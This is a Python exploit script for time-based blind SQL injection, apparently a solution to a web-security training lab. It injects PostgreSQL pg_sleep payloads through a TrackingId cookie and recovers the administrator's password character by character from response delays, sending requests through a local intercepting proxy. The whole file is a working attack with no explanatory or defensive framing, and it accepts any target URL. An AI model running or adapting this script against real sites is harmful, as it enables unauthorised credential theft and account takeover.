import sys
import requests
import urllib3
from urllib.parse import quote
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {'http':"http://127.0.0.1:8080", 'https':"http://127.0.0.1:8080"}

def sqli_password(url):
    password_extracted =""

    for i in range(1,21):
        for j in range(48,123):     #ascii equivalent from "0" to "z"
            char = chr(j)
            sqli_payload = (
                        "'; SELECT CASE WHEN (SUBSTRING(password,%s,1)='%s') "
                        "THEN pg_sleep(10) ELSE pg_sleep(0) END "
                        "FROM users WHERE username='administrator' --"
                    ) % (i, char)
            sqli_payload_encoded =quote(sqli_payload)
            cookie= {'TrackingId' : 'U7EkizWpr60fjr0J' + sqli_payload_encoded, 'session': 'StrzvQRRjGdmlNav6Yc8JyH3VNUFS4Ov' }
            r = requests.get(url, cookies = cookie, verify = False, proxies = proxies)
            duration = r.elapsed.total_seconds()
            if duration>=10.0:
                password_extracted += char
                sys.stdout.write('\r' + password_extracted)
                sys.stdout.flush()
                break
    print ("\n (+) Password extracted: " + password_extracted)



def main():
    if len(sys.argv)!=2:
        print(" (+) Usage: python3 script.py <URL>")
        print(" (+) Example: python3 script.py https://example.com")

    url = sys.argv[1]
    print(" (+) Retrieving administrator password")
    sqli_password(url)

if __name__ == "__main__":
    main()

